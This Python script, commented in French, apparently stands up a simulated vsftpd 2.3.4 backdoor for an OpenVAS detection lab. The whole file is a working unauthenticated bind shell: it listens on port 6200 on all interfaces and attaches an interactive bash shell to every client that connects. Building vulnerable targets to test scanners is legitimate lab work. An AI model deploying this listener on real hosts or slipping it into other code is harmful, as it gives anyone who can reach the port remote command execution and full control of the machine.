import socket
import subprocess
import threading
import sys
import logging
import time

# Configure logging
logging.basicConfig(filename='/var/log/vsftpd_backdoor.log', level=logging.INFO, 
                    format='%(asctime)s - %(levelname)s - %(message)s')

def start_backdoor_service():
    """Ecoute sur le port 6200 et donne un shell root"""
    try:
        logging.info("Backdoor service started on port 6200")
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(('0.0.0.0', 6200))
        server.listen(5)
        
        while True:
            client, addr = server.accept()
            logging.warning(f"Backdoor connection established from {addr}")
            
            # Rediriger stdin/stdout/stderr vers le socket
            # Pour une simulation simple, on utilise subprocess
            proc = subprocess.Popen(
                ["/bin/bash", "-i"],
                stdin=client.fileno(),
                stdout=client.fileno(),
                stderr=client.fileno(),
                shell=False
            )
            proc.wait()
            client.close()
            
    except Exception as e:
        logging.error(f"Backdoor service error: {e}")

if __name__ == "__main__":
    # Ce script est lancé en background
    # Il écoute en permanence sur le port 6200 (ce qui simule l'état post-exploitation ou activé)
    # Dans la vraie faille vsftpd 2.3.4, le port s'ouvre SEULEMENT après un login avec ":)"
    # Ici pour simplifier la détection par OpenVAS, on laisse le port ouvert ou on simule le trigger.
    
    # Pour coller au scénario OpenVAS qui check le port 6200 directement:
    start_backdoor_service()
